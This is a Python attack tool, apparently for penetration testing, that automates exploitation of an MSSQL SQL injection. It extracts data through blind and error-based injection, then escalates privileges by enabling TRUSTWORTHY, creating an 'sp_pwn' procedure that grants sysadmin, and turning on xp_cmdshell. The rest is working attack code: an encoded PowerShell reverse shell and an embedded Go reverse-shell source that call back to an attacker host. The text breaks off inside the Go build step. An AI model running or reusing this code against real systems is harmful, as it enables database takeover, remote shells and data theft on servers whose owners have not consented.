#!/usr/bin/env python3
"""
MSSQL SQL Injection Privilege Auditor

Automated privilege enumeration and escalation-path discovery
through a confirmed MSSQL SQL injection point.  Detects extraction
technique (error-based / boolean-blind), then enumerates identity,
roles, impersonation rights, linked servers and xp_cmdshell status.
Prints exact injection payloads for every finding.

Usage:
  python mssql_priv_audit.py \\
    --url 'http://target/page?search=a' --param search \\
    --close "'" --comment '-- -'

Authorized security testing only.
"""

import argparse
import functools
import http.server
import os
import re
import base64
import random
import shutil
import string
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse

try:
    import requests as _req
    _req.packages.urllib3.disable_warnings()
except ImportError:
    sys.exit("[!] 'requests' library required: pip install requests")


# ── Output helpers ──────────────────────────────────────────────────

USE_COLOR = sys.stdout.isatty()


class _C:
    RST = "\x1b[0m"
    BOLD = "\x1b[1m"
    DIM = "\x1b[2m"
    RED = "\x1b[91m"
    GRN = "\x1b[92m"
    YEL = "\x1b[93m"
    CYN = "\x1b[96m"
    WHT = "\x1b[97m"


def _c(text, *codes):
    if not USE_COLOR:
        return str(text)
    return "".join(codes) + str(text) + _C.RST


def info(msg=""):
    print(_c("[*]", _C.CYN), msg)


def good(msg=""):
    print(_c("[+]", _C.GRN, _C.BOLD), msg)


def bad(msg=""):
    print(_c("[-]", _C.RED, _C.BOLD), msg)


def warn(msg=""):
    print(_c("[!]", _C.YEL, _C.BOLD), msg)


def _phase(title):
    width = 60
    fill = max(0, width - len(title) - 5)
    print()
    print(_c(f"━━━ {title} ", _C.BOLD, _C.WHT) + _c("━" * fill, _C.DIM))


def _box(title, lines):
    border = _c("│", _C.DIM)
    cap = max(0, 54 - len(title))
    print(f"    {_c('┌─ ' + title + ' ', _C.DIM)}{_c('─' * cap, _C.DIM)}")
    for line in lines:
        if line == "":
            print(f"    {border}")
        else:
            print(f"    {border} {line}")
    print(f"    {_c('└' + '─' * 57, _C.DIM)}")


BANNER = """
==============================================================
  MSSQL Injection Privilege Auditor
  Automated privilege enumeration through SQLi
=============================================================="""

DISCLAIMER = (
    "Authorized security testing only.  You are solely responsible\n"
    "for any legal consequences of misuse."
)

GO_REVSHELL_SRC = """\
package main

import (
\t"net"
\t"os/exec"
\t"syscall"
)

func main() {
\tc, e := net.Dial("tcp", "LHOST:LPORT")
\tif e != nil {
\t\treturn
\t}
\tdefer c.Close()
\tp := exec.Command("cmd.exe")
\tp.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
\tp.Stdin = c
\tp.Stdout = c
\tp.Stderr = c
\tp.Run()
}
"""


def _check_go_installed():
    try:
        r = subprocess.run(["go", "version"], capture_output=True, text=True)
        if r.returncode == 0:
            ver = r.stdout.strip()
            good(f"Go found: {ver}")
            return True
    except FileNotFoundError:
        pass
    return False


def _prompt_install_go():
    warn("Go is not installed (required for --shell-type go)")
    try:
        ans = input(
            _c("[?]", _C.YEL, _C.BOLD)
            + " Install Go via apt? [y/N] ").strip().lower()
    except (EOFError, KeyboardInterrupt):
        return False
    if ans not in ("y", "yes"):
        return False
    info("Installing Go (sudo apt install -y golang-go)…")
    r = subprocess.run(
        ["sudo", "apt", "install", "-y", "golang-go"],
        capture_output=False)
    if r.returncode != 0:
        bad("Go installation failed — install manually and retry")
        return False
    good("Go installed successfully")
    return True


def _ensure_go():
    if _check_go_installed():
        return True
    if _prompt_install_go():
        return _check_go_installed()
    bad("Cannot continue without Go — exiting")
    return False


class _QuietHTTPHandler(http.server.SimpleHTTPRequestHandler):
    def log_message(self, fmt, *a):
        info(f"  HTTP ← {self.client_address[0]}  {a[0] if a else ''}")


# ── Injection engine ────────────────────────────────────────────────

class SQLiEngine:
    """Build, send and interpret SQL-injection payloads."""

    def __init__(self, url, param, close, comment, method="GET",
                 data=None, cookies=None, headers=None, proxy=None,
                 timeout=10, delay=0, verbose=False):
        self.param = param
        self.close = close or ""
        self.comment = (" " + comment) if comment else ""
        self.method = method.upper()
        self.timeout = timeout
        self.delay = delay
        self.verbose = verbose
        self.request_count = 0

        parsed = urllib.parse.urlparse(url)
        self.base_url = urllib.parse.urlunparse(
            (parsed.scheme, parsed.netloc, parsed.path, "", "", ""))
        self.base_qs = urllib.parse.parse_qsl(
            parsed.query, keep_blank_values=True)

        self.post_qs = []
        if data:
            self.post_qs = urllib.parse.parse_qsl(
                data, keep_blank_values=True)

        self.session = _req.Session()
        self.session.verify = False
        self.session.headers["User-Agent"] = (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36")

        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}
        if cookies:
            for pair in cookies.split(";"):
                k, _, v = pair.strip().partition("=")
                if k:
                    self.session.cookies.set(k.strip(), v.strip())
        if headers:
            for h in headers:
                k, _, v = h.partition(":")
                self.session.headers[k.strip()] = v.strip()

        self.has_boolean = False
        self.has_error = False
        self.has_stacked = False
        self._bool_method = None

    # ── request helpers ─────────────────────────────────────────────

    def _send(self, injection, timeout_override=None):
        self.request_count += 1
        if self.delay > 0:
            time.sleep(self.delay)

        payload = self.close + injection + self.comment
        to = timeout_override or self.timeout

        if self.method == "GET":
            qs = self._inject_qs(self.base_qs, payload)
            resp = self.session.get(self.base_url, params=qs, timeout=to)
        else:
            qs = self._inject_qs(self.post_qs, payload)
            resp = self.session.post(
                self.base_url, data=qs, timeout=to,
                params=self.base_qs if self.base_qs else None)

        if self.verbose:
            info(f"  → {resp.status_code} | {len(resp.text)} chars")
        return resp

    def _send_timed(self, injection):
        self.request_count += 1
        if self.delay > 0:
            time.sleep(self.delay)

        payload = self.close + injection + self.comment
        to = max(self.timeout, 15)

        start = time.time()
        if self.method == "GET":
            qs = self._inject_qs(self.base_qs, payload)
            resp = self.session.get(self.base_url, params=qs, timeout=to)
        else:
            qs = self._inject_qs(self.post_qs, payload)
            resp = self.session.post(
                self.base_url, data=qs, timeout=to,
                params=self.base_qs if self.base_qs else None)
        elapsed = time.time() - start
        return resp, elapsed

    def _inject_qs(self, qs_pairs, payload):
        out, done = [], False
        for k, v in qs_pairs:
            if k == self.param and not done:
                out.append((k, v + payload))
                done = True
            else:
                out.append((k, v))
        return out

    def orig_value(self):
        for k, v in (self.base_qs + self.post_qs):
            if k == self.param:
                return v
        return ""

    # ── calibration ─────────────────────────────────────────────────

    def calibrate(self):
        _phase("Technique Detection")

        self._calibrate_boolean()
        self._calibrate_error()
        self._calibrate_stacked()

        return self.has_boolean or self.has_error

    def _calibrate_boolean(self):
        info("Testing boolean-based blind…")
        try:
            t1 = self._send(" AND 1=1")
            t2 = self._send(" AND 1=1")
            f1 = self._send(" AND 1=2")
            f2 = self._send(" AND 1=2")
        except Exception as exc:
            warn(f"Request failed: {exc}")
            return

        tl = (len(t1.text) + len(t2.text)) / 2
        fl = (len(f1.text) + len(f2.text)) / 2
        tc, fc = t1.status_code, f1.status_code

        info(f"  True  → status {tc}, ~{int(tl)} chars")
        info(f"  False → status {fc}, ~{int(fl)} chars")

        if tc != fc:
            self._bool_method = ("status", tc)
            self.has_boolean = True
            good(f"Boolean blind confirmed (status {tc} vs {fc})")
        elif abs(tl - fl) > 20:
            thresh = (tl + fl) / 2
            self._bool_method = ("length", thresh, tl > fl)
            self.has_boolean = True
            good(f"Boolean blind confirmed (length {int(tl)} vs {int(fl)})")
        else:
            for line in t1.text.splitlines():
                snip = line.strip()[:80]
                if snip and len(snip) > 10 and snip not in f1.text:
                    self._bool_method = ("keyword", snip, True)
                    self.has_boolean = True
                    good("Boolean blind confirmed (keyword diff)")
                    return
            bad("Boolean blind not detected")

    def _calibrate_error(self):
        info("Testing error-based extraction…")
        for expr in (" AND 1=CONVERT(int,@@SERVERNAME)",
                     " AND 1=CAST(@@SERVERNAME AS int)"):
            try:
                resp = self._send(expr)
                val = self._parse_error(resp.text)
                if val:
                    self.has_error = True
                    good(f"Error-based confirmed (@@SERVERNAME = {val})")
                    return
            except Exception:
                pass
        bad("Error-based: errors not reflected in response")

    def _calibrate_stacked(self):
        info("Testing stacked queries (2 s delay)…")
        try:
            _, elapsed = self._send_timed("; WAITFOR DELAY '0:0:2'")
            if elapsed >= 1.5:
                self.has_stacked = True
                good(f"Stacked queries confirmed ({elapsed:.1f}s)")
                return
            _, elapsed = self._send_timed(" WAITFOR DELAY '0:0:2'")
            if elapsed >= 1.5:
                self.has_stacked = True
                good(f"Stacked queries confirmed, no semicolon ({elapsed:.1f}s)")
                return
            warn(f"Stacked queries not confirmed ({elapsed:.1f}s)")
        except Exception:
            warn("Stacked queries: request failed / timed out")

    # ── error parsing ───────────────────────────────────────────────

    @staticmethod
    def _parse_error(text):
        text = (text.replace("&#39;", "'").replace("&#x27;", "'")
                    .replace("&amp;", "&").replace("&lt;", "<")
                    .replace("&gt;", ">").replace("&quot;", '"'))
        for pat in (
            r"(?:n?varchar|character)(?: value)? '([^']+)'",
            r"CAST or CONVERT.*?'([^']+)'",
        ):
            m = re.search(pat, text, re.IGNORECASE)
            if m:
                return m.group(1)
        return None

    # ── boolean primitives ──────────────────────────────────────────

    def test_bool(self, condition):
        resp = self._send(f" AND ({condition})")
        return self._is_true(resp)

    def _is_true(self, resp):
        kind = self._bool_method[0]
        if kind == "status":
            return resp.status_code == self._bool_method[1]
        if kind == "length":
            _, thresh, bigger = self._bool_method
            return (len(resp.text) > thresh) if bigger else (len(resp.text) < thresh)
        if kind == "keyword":
            _, kw, on_true = self._bool_method
            return (kw in resp.text) == on_true
        return False

    # ── extraction: strings ─────────────────────────────────────────

    def extract_string(self, query, label="", max_len=200):
        if self.has_error:
            val = self._err_string(query)
            if val is not None:
                if label:
                    good(f"{label}: {_c(val, _C.GRN, _C.BOLD)}")
                return val
        if self.has_boolean:
            return self._bool_string(query, max_len, label)
        return None

    def _err_string(self, query):
        for tpl in ("CONVERT(int,({q}))", "CAST(({q}) AS int)"):
            resp = self._send(f" AND 1={tpl.format(q=query)}")
            val = self._parse_error(resp.text)
            if val is not None:
                return val
        return None

    def _bool_string(self, query, max_len, label):
        length = self._bool_len(query, max_len)
        if length == 0:
            if label:
                good(f"{label}: {_c('(empty)', _C.DIM)}")
            return ""
        buf = []
        prefix = f"  {label}: " if label else "  "
        for pos in range(1, length + 1):
            buf.append(self._bool_char(query, pos))
            sys.stdout.write(
                f"\r{prefix}{_c(''.join(buf), _C.GRN, _C.BOLD)}"
                f" [{pos}/{length}]  ")
            sys.stdout.flush()
        sys.stdout.write("\n")
        return "".join(buf)

    def _bool_len(self, query, cap):
        hi = cap
        for bound in (1, 3, 8, 15, 30, 60, 100, 200):
            if bound > cap:
                break
            if not self.test_bool(f"LEN(({query}))>={bound}"):
                hi = bound - 1
                break
        lo = 0
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if self.test_bool(f"LEN(({query}))>={mid}"):
                lo = mid
            else:
                hi = mid - 1
        return lo

    def _bool_char(self, query, pos):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if self.test_bool(
                    f"ASCII(SUBSTRING(({query}),{pos},1))>={mid}"):
                lo = mid
            else:
                hi = mid - 1
        return chr(lo)

    # ── extraction: integers ────────────────────────────────────────

    def extract_bit(self, query):
        if self.has_error:
            val = self._err_int(query)
            if val is not None:
                return val
        if self.has_boolean:
            return 1 if self.test_bool(f"({query})=1") else 0
        return None

    def extract_int(self, query, cap=10000):
        if self.has_error:
            val = self._err_int(query)
            if val is not None:
                return val
        if self.has_boolean:
            hi = cap
            for bound in (1, 5, 10, 50, 100, 500, 1000):
                if bound > cap:
                    break
                if not self.test_bool(f"({query})>={bound}"):
                    hi = bound - 1
                    break
            lo = 0
            while lo < hi:
                mid = (lo + hi + 1) // 2
                if self.test_bool(f"({query})>={mid}"):
                    lo = mid
                else:
                    hi = mid - 1
            return lo
        return None

    def _err_int(self, query):
        resp = self._send(
            f" AND 1=CONVERT(int,"
            f"CHAR(126)+CAST(({query}) AS VARCHAR)+CHAR(126))")
        val = self._parse_error(resp.text)
        if val and val.startswith("~") and val.endswith("~"):
            try:
                return int(val[1:-1])
            except ValueError:
                pass
        return None

    # ── extraction: row sets ────────────────────────────────────────

    def extract_rows(self, row_query_tpl, count, label_prefix=""):
        results = []
        for i in range(1, count + 1):
            q = row_query_tpl.format(rn=i)
            lab = f"{label_prefix}[{i}/{count}]" if label_prefix else ""
            val = self.extract_string(q, label=lab)
            if val:
                results.append(val)
        return results

    # ── stacked execution ───────────────────────────────────────────

    def exec_stacked(self, sql):
        """Execute SQL via stacked query injection."""
        return self._send(f"; {sql}")


# ── MSSQL audit ─────────────────────────────────────────────────────

class MSSQLAudit:
    """Runs all enumeration phases and reports findings."""

    def __init__(self, engine, attacker_ip=None, exec_engine=None,
                 shell_type="ps", http_port=80):
        self.e = engine
        self.x = exec_engine or engine   # engine for stacked execution
        self.attacker_ip = attacker_ip or "<YOUR_IP>"
        self.shell_type = shell_type
        self.http_port = http_port

        self.login = self.db_user = self.database = None
        self.server = self.version = None
        self.is_sysadmin = False
        self.is_dbowner = False
        self.db_trustworthy = None
        self.db_owner_login = None
        self.db_owner_is_sa = None
        self.impersonate_logins = []
        self.impersonate_users = []
        self.linked_servers = []
        self.cmdshell_enabled = None
        self.sa_path = None          # ("impersonate_login", name)
        self._has_sp_pwn = False

    # ── orchestrator ────────────────────────────────────────────────

    def run_all(self, escalate=False, cmd=None, rev=None):
        self.enum_identity()
        self.enum_roles()
        if self.is_dbowner:
            self.enum_trustworthy()
        self.enum_impersonation()
        self.enum_linked_servers()
        self.enum_cmdshell()

        escalated = False
        if escalate:
            if self.is_sysadmin and self.cmdshell_enabled:
                escalated = True
                good("Already sysadmin with xp_cmdshell — skipping escalation")
            else:
                escalated = self.attempt_escalation()

            if escalated and cmd:
                self.run_command(cmd)
            if escalated and rev:
                ip, port = rev
                self.send_revshell(ip, port)
            if self._has_sp_pwn and not rev:
                self.cleanup()

        if not escalated:
            self.show_exploitation()
        self.show_summary()

    # ── Phase 1 ─────────────────────────────────────────────────────

    def enum_identity(self):
        _phase("Identity")
        e = self.e
        self.login    = e.extract_string("SELECT SYSTEM_USER",   label="Login")
        self.db_user  = e.extract_string("SELECT USER_NAME()",   label="DB User")
        self.database = e.extract_string("SELECT DB_NAME()",     label="Database")
        self.server   = e.extract_string("SELECT @@SERVERNAME",  label="Server")
        self.version  = e.extract_string(
            "SELECT SUBSTRING(@@VERSION,1,90)", label="Version")

    # ── Phase 2 ─────────────────────────────────────────────────────

    def enum_roles(self):
        _phase("Server & Database Roles")
        checks = [
            ("sysadmin",      "IS_SRVROLEMEMBER('sysadmin')"),
            ("securityadmin", "IS_SRVROLEMEMBER('securityadmin')"),
            ("serveradmin",   "IS_SRVROLEMEMBER('serveradmin')"),
            ("setupadmin",    "IS_SRVROLEMEMBER('setupadmin')"),
            ("db_owner",      "IS_ROLEMEMBER('db_owner')"),
        ]
        for name, expr in checks:
            val = self.e.extract_bit(expr)
            if val is None:
                warn(f"  {name:20s} → could not determine")
            elif val == 1:
                good(f"  {name:20s} → {_c('YES', _C.GRN, _C.BOLD)}")
                if name == "sysadmin":
                    self.is_sysadmin = True
                elif name == "db_owner":
                    self.is_dbowner = True
            else:
                bad(f"  {name:20s} → NO")

    # ── Phase 2b — db_owner detail ─────────────────────────────────

    def enum_trustworthy(self):
        _phase("db_owner Escalation Check")
        e = self.e
        db = self.database or "GearVaultShop"

        tw = e.extract_int(
            f"SELECT COUNT(*) FROM sys.databases "
            f"WHERE name='{db}' AND is_trustworthy_on=1", cap=2)
        if tw is not None:
            self.db_trustworthy = (tw >= 1)
            if self.db_trustworthy:
                good(f"Database {_c(db, _C.BOLD)} is "
                     f"{_c('TRUSTWORTHY', _C.GRN, _C.BOLD)}")
            else:
                warn(f"Database {_c(db, _C.BOLD)} is "
                     f"{_c('NOT trustworthy', _C.YEL)}")
        else:
            warn("Could not read is_trustworthy_on")

        owner = e.extract_string(
            f"SELECT SUSER_SNAME(owner_sid) FROM sys.databases "
            f"WHERE name='{db}'", label="DB owner")
        self.db_owner_login = owner

        if owner:
            is_sa = e.extract_bit(
                f"SELECT IS_SRVROLEMEMBER('sysadmin','{owner}')")
            self.db_owner_is_sa = (is_sa == 1)
            if self.db_owner_is_sa:
                good(f"  Owner {_c(owner, _C.BOLD)} is "
                     f"{_c('sysadmin', _C.GRN, _C.BOLD)}")
            else:
                bad(f"  Owner {_c(owner, _C.BOLD)} is not sysadmin")

        if self.db_trustworthy and self.db_owner_is_sa:
            good(_c("★ db_owner escalation to sysadmin is VIABLE",
                     _C.GRN, _C.BOLD))
            self.sa_path = ("trustworthy_dbowner", owner)
        elif self.db_owner_is_sa and not self.db_trustworthy:
            info("Owner is sysadmin but DB is not trustworthy yet")
            info("Escalation will attempt TRUSTWORTHY ON + procedure")

    # ── Phase 3 ─────────────────────────────────────────────────────

    def enum_impersonation(self):
        _phase("Impersonation Rights")
        e = self.e

        # -- server-level (EXECUTE AS LOGIN) --
        info("Checking EXECUTE AS LOGIN…")
        n = e.extract_int(
            "SELECT COUNT(*) FROM sys.server_permissions "
            "WHERE permission_name='IMPERSONATE' "
            "AND grantee_principal_id=SUSER_ID()")

        if n and n > 0:
            good(f"Found {n} impersonatable login(s)")
            tpl = (
                "SELECT name FROM ("
                "SELECT sp.name,ROW_NUMBER() OVER (ORDER BY sp.name) AS rn "
                "FROM sys.server_permissions p "
                "JOIN sys.server_principals sp "
                "ON sp.principal_id=p.major_id "
                "WHERE p.permission_name='IMPERSONATE' "
                "AND p.grantee_principal_id=SUSER_ID()) t "
                "WHERE rn={rn}")
            self.impersonate_logins = e.extract_rows(tpl, n, "  Login ")

            for login in self.impersonate_logins:
                is_sa = e.extract_bit(
                    f"SELECT IS_SRVROLEMEMBER('sysadmin','{login}')")
                tag = (_c("sysadmin!", _C.GRN, _C.BOLD)
                       if is_sa else "not sysadmin")
                good(f"    → {_c(login, _C.BOLD)} ({tag})")
                if is_sa and not self.sa_path:
                    self.sa_path = ("impersonate_login", login)
        else:
            bad("No server-level impersonation rights")

        # -- database-level (EXECUTE AS USER) --
        info("Checking EXECUTE AS USER…")
        n = e.extract_int(
            "SELECT COUNT(*) FROM sys.database_permissions "
            "WHERE permission_name='IMPERSONATE' "
            "AND grantee_principal_id=USER_ID()")

        if n and n > 0:
            good(f"Found {n} impersonatable DB user(s)")
            tpl = (
                "SELECT name FROM ("
                "SELECT dp.name,ROW_NUMBER() OVER (ORDER BY dp.name) AS rn "
                "FROM sys.database_permissions p "
                "JOIN sys.database_principals dp "
                "ON dp.principal_id=p.major_id "
                "WHERE p.permission_name='IMPERSONATE' "
                "AND p.grantee_principal_id=USER_ID()) t "
                "WHERE rn={rn}")
            self.impersonate_users = e.extract_rows(tpl, n, "  User ")
            for u in self.impersonate_users:
                good(f"    → {_c(u, _C.BOLD)}")
        else:
            bad("No database-level impersonation rights")

    # ── Phase 4 ─────────────────────────────────────────────────────

    def enum_linked_servers(self):
        _phase("Linked Servers")
        e = self.e

        n = e.extract_int(
            "SELECT COUNT(*) FROM master..sysservers WHERE srvid>0")

        if n and n > 0:
            good(f"Found {n} linked server(s)")
            tpl = (
                "SELECT srvname FROM ("
                "SELECT srvname,ROW_NUMBER() OVER "
                "(ORDER BY srvname) AS rn "
                "FROM master..sysservers WHERE srvid>0) t "
                "WHERE rn={rn}")
            self.linked_servers = e.extract_rows(tpl, n, "  Server ")
            for srv in self.linked_servers:
                good(f"    → {_c(srv, _C.BOLD)}")
        else:
            bad("No remote linked servers found")

    # ── Phase 5 ─────────────────────────────────────────────────────

    def enum_cmdshell(self):
        _phase("xp_cmdshell Status")
        e = self.e

        enabled = e.extract_bit(
            "SELECT CONVERT(int,value_in_use) "
            "FROM sys.configurations WHERE name='xp_cmdshell'")
        if enabled is not None:
            self.cmdshell_enabled = (enabled == 1)
            if self.cmdshell_enabled:
                good(f"xp_cmdshell is {_c('ENABLED', _C.GRN, _C.BOLD)}")
            else:
                warn(f"xp_cmdshell is {_c('DISABLED', _C.YEL)}")
        else:
            warn("Could not read sys.configurations (access denied?)")

        adv = e.extract_bit(
            "SELECT CONVERT(int,value_in_use) "
            "FROM sys.configurations WHERE name='show advanced options'")
        if adv is not None:
            info(f"  show advanced options: {'ON' if adv else 'OFF'}")

    # ── Active escalation ──────────────────────────────────────────

    def attempt_escalation(self):
        _phase("Active Escalation")
        x = self.x

        if not x.has_stacked:
            bad("Stacked queries unavailable — cannot attempt escalation")
            bad("If stacked queries work on a different endpoint, use:")
            info("  --exec-url '...' --exec-param ... --exec-close ...")
            return False

        if self.is_sysadmin and self.cmdshell_enabled:
            good("Already sysadmin with xp_cmdshell enabled")
            return True

        if self.is_sysadmin:
            if self._enable_cmdshell_stacked():
                return True
            warn("Direct sp_configure failed (stale connection token)")
            warn("Falling back to EXECUTE AS OWNER procedure…")

        if self.is_dbowner and self.db_owner_is_sa:
            return self._escalate_dbowner()

        if self.sa_path and self.sa_path[0] == "impersonate_login":
            return self._escalate_impersonate()

        bad("No automatic escalation path available")
        return False

    def _escalate_dbowner(self):
        x = self.x
        db = self.database
        login = self.login

        # Step 1: TRUSTWORTHY
        if not self.db_trustworthy:
            info("Step 1: Enabling TRUSTWORTHY…")
            x.exec_stacked(f"ALTER DATABASE [{db}] SET TRUSTWORTHY ON")
            time.sleep(0.5)
            tw = self.e.extract_bit(
                f"SELECT is_trustworthy_on FROM sys.databases "
                f"WHERE name='{db}'")
            if tw == 1:
                good("  TRUSTWORTHY → ON")
                self.db_trustworthy = True
            else:
                warn("  TRUSTWORTHY still shows OFF — trying procedure anyway")
        else:
            good("Step 1: TRUSTWORTHY already ON")

        # Step 2: Create all-in-one procedure via dynamic SQL
        info("Step 2: Creating escalation procedure (sp_pwn)…")
        proc = (
            f"CREATE OR ALTER PROCEDURE dbo.sp_pwn "
            f"@c VARCHAR(8000)='whoami' "
            f"WITH EXECUTE AS OWNER AS "
            f"BEGIN "
            f"EXEC master.dbo.sp_addsrvrolemember '{login}','sysadmin' "
            f"EXEC sp_configure 'show advanced options',1 "
            f"RECONFIGURE WITH OVERRIDE "
            f"EXEC sp_configure 'xp_cmdshell',1 "
            f"RECONFIGURE WITH OVERRIDE "
            f"IF OBJECT_ID('dbo.cmd_out') IS NOT NULL "
            f"DROP TABLE dbo.cmd_out "
            f"CREATE TABLE dbo.cmd_out"
            f"(id INT IDENTITY(1,1),line VARCHAR(8000)) "
            f"INSERT INTO dbo.cmd_out EXEC master..xp_cmdshell @c "
            f"END"
        )
        escaped = proc.replace("'", "''")
        x.exec_stacked(f"USE [{db}]; EXEC('{escaped}')")
        time.sleep(0.5)
        good("  sp_pwn created")
        self._has_sp_pwn = True

        # Step 3: Execute (escalate + enable cmdshell + whoami)
        info("Step 3: Executing sp_pwn…")
        x.exec_stacked(f"USE [{db}]; EXEC dbo.sp_pwn")
        time.sleep(1.0)

        # Step 4: Verify
        is_sa = self.e.extract_bit(
            "SELECT IS_SRVROLEMEMBER('sysadmin')")
        if is_sa == 1:
            good(f"  {_c(login, _C.BOLD)} → "
                 f"{_c('SYSADMIN', _C.GRN, _C.BOLD)}")
            self.is_sysadmin = True
        else:
            warn("  sysadmin not reflected in this connection")

        enabled = self.e.extract_bit(
            "SELECT CONVERT(int,value_in_use) "
            "FROM sys.configurations WHERE name='xp_cmdshell'")
        if enabled == 1:
            good(f"  xp_cmdshell → {_c('ENABLED', _C.GRN, _C.BOLD)}")
            self.cmdshell_enabled = True
        else:
            warn("  xp_cmdshell not verified")

        if not self.is_sysadmin and not self.cmdshell_enabled:
            bad("  Escalation failed — procedure likely lacked permission")
            bad("  (TRUSTWORTHY must be ON for cross-database EXECUTE AS OWNER)")
            return False

        # Step 5: Show whoami output
        self._read_cmd_output()
        return True

    def _escalate_impersonate(self):
        _, target = self.sa_path
        x = self.x
        db = self.database
        imp = f"EXECUTE AS LOGIN = '{target}'"

        info(f"Escalating via impersonation → {target}…")

        # Enable cmdshell (all in one stacked query under impersonation)
        info("Step 1: Enabling xp_cmdshell…")
        x.exec_stacked(
            f"{imp}; "
            "EXEC sp_configure 'show advanced options',1; "
            "RECONFIGURE WITH OVERRIDE; "
            "EXEC sp_configure 'xp_cmdshell',1; "
            "RECONFIGURE WITH OVERRIDE")
        time.sleep(0.5)

        enabled = self.e.extract_bit(
            "SELECT CONVERT(int,value_in_use) "
            "FROM sys.configurations WHERE name='xp_cmdshell'")
        if enabled == 1:
            good(f"  xp_cmdshell → {_c('ENABLED', _C.GRN, _C.BOLD)}")
            self.cmdshell_enabled = True

        # Run whoami via impersonation
        info("Step 2: Running whoami…")
        x.exec_stacked(
            f"USE [{db}]; "
            "IF OBJECT_ID('dbo.cmd_out') IS NOT NULL "
            "DROP TABLE dbo.cmd_out; "
            "CREATE TABLE dbo.cmd_out"
            "(id INT IDENTITY(1,1),line VARCHAR(8000)); "
            f"{imp}; "
            "INSERT INTO dbo.cmd_out EXEC master..xp_cmdshell 'whoami'")
        time.sleep(1.0)

        self._read_cmd_output()
        return True

    def _enable_cmdshell_stacked(self):
        x = self.x

        info("Already sysadmin — enabling xp_cmdshell…")
        x.exec_stacked(
            "EXEC sp_configure 'show advanced options',1; "
            "RECONFIGURE WITH OVERRIDE; "
            "EXEC sp_configure 'xp_cmdshell',1; "
            "RECONFIGURE WITH OVERRIDE")
        time.sleep(0.5)

        enabled = self.e.extract_bit(
            "SELECT CONVERT(int,value_in_use) "
            "FROM sys.configurations WHERE name='xp_cmdshell'")
        if enabled == 1:
            good(f"  xp_cmdshell → {_c('ENABLED', _C.GRN, _C.BOLD)}")
            self.cmdshell_enabled = True
            return True

        bad("  Could not enable xp_cmdshell")
        return False

    def _read_cmd_output(self):
        db = self.database
        count = self.e.extract_int(
            f"SELECT COUNT(*) FROM [{db}].dbo.cmd_out "
            f"WHERE line IS NOT NULL", cap=100)

        if count and count > 0:
            good(f"Command output ({count} line(s)):")
            for i in range(1, min(count + 1, 21)):
                line = self.e.extract_string(
                    f"SELECT TOP 1 line FROM ("
                    f"SELECT id,line,"
                    f"ROW_NUMBER() OVER (ORDER BY id) AS rn "
                    f"FROM [{db}].dbo.cmd_out "
                    f"WHERE line IS NOT NULL) t WHERE rn={i}")
                if line:
                    print(f"    {_c(line, _C.GRN)}")
        else:
            warn("No command output captured")

    def run_command(self, cmd):
        _phase(f"Command: {cmd}")
        x = self.x
        db = self.database
        safe = cmd.replace("'", "''")

        if self._has_sp_pwn:
            info("Executing via sp_pwn…")
            x.exec_stacked(f"USE [{db}]; EXEC dbo.sp_pwn @c='{safe}'")
        elif self.sa_path and self.sa_path[0] == "impersonate_login":
            _, target = self.sa_path
            info(f"Executing via impersonation → {target}…")
            x.exec_stacked(
                f"USE [{db}]; "
                "IF OBJECT_ID('dbo.cmd_out') IS NOT NULL "
                "DROP TABLE dbo.cmd_out; "
                "CREATE TABLE dbo.cmd_out"
                "(id INT IDENTITY(1,1),line VARCHAR(8000)); "
                f"EXECUTE AS LOGIN = '{target}'; "
                f"INSERT INTO dbo.cmd_out "
                f"EXEC master..xp_cmdshell '{safe}'")
        else:
            info("Executing directly…")
            x.exec_stacked(
                f"USE [{db}]; "
                "IF OBJECT_ID('dbo.cmd_out') IS NOT NULL "
                "DROP TABLE dbo.cmd_out; "
                "CREATE TABLE dbo.cmd_out"
                "(id INT IDENTITY(1,1),line VARCHAR(8000)); "
                f"INSERT INTO dbo.cmd_out "
                f"EXEC xp_cmdshell '{safe}'")

        time.sleep(1.0)
        self._read_cmd_output()

    def _exec_os_cmd(self, cmd):
        x = self.x
        db = self.database
        safe = cmd.replace("'", "''")
        if self._has_sp_pwn:
            x.exec_stacked(f"USE [{db}]; EXEC dbo.sp_pwn @c='{safe}'")
        elif self.sa_path and self.sa_path[0] == "impersonate_login":
            _, target = self.sa_path
            x.exec_stacked(
                f"EXECUTE AS LOGIN = '{target}'; "
                f"EXEC master..xp_cmdshell '{safe}'")
        else:
            x.exec_stacked(f"EXEC xp_cmdshell '{safe}'")

    def send_revshell(self, ip, port):
        if self.shell_type == "go":
            self._send_go_revshell(ip, port)
        else:
            self._send_ps_revshell(ip, port)

    def _send_ps_revshell(self, ip, port):
        _phase(f"Reverse Shell (PowerShell) → {ip}:{port}")

        ps = (
            f"$c=New-Object System.Net.Sockets.TCPClient('{ip}',{port});"
            "$s=$c.GetStream();"
            "[byte[]]$b=0..65535|%{0};"
            "while(($i=$s.Read($b,0,$b.Length)) -ne 0)"
            "{$d=(New-Object -TypeName System.Text.ASCIIEncoding)"
            ".GetString($b,0,$i);"
            "$r=(iex $d 2>&1|Out-String);"
            "$r2=$r+'PS '+(pwd).Path+'> ';"
            "$sb=([text.encoding]::ASCII).GetBytes($r2);"
            "$s.Write($sb,0,$sb.Length);$s.Flush()};"
            "$c.Close()"
        )
        encoded = base64.b64encode(ps.encode("utf-16-le")).decode()
        shell_cmd = f"powershell -ep bypass -e {encoded}"

        good("Sending PowerShell reverse shell…")
        info(f"  Catch it:  nc -lvnp {port}")
        print()

        self._exec_os_cmd(shell_cmd)
        good("Payload sent — check your listener")

    def _build_go_shell(self, ip, port):
        tmpdir = tempfile.mkdtemp(prefix="gv_")
        src_path = os.path.join(tmpdir, "r.go")
        exe_path = os.path.join(tmpdir,
                                "".join(random.choices(
                                    string.ascii_lowercase, k=8)) + ".exe")
        with open(src_path, "w") as f:
            f.write(GO_REVSHELL_SRC
                    .replace("LHOST", ip)
                    .replace("LPORT", str(port)))

        info("Cross-compiling for Windows (amd64)…")
        env = {**os.environ, "GOOS": "windows", "GOARCH": "amd64",
               "CGO_ENABLED": "0"}
        r = subprocess.run(
            ["go", "build", "-ldflags=-s -w", "-o", exe_path, src_path],
            env=env, capture_output=True, text=True)
        if r.returncode != 0:
            bad(f"Go build failed: {r.stderr.strip()}")
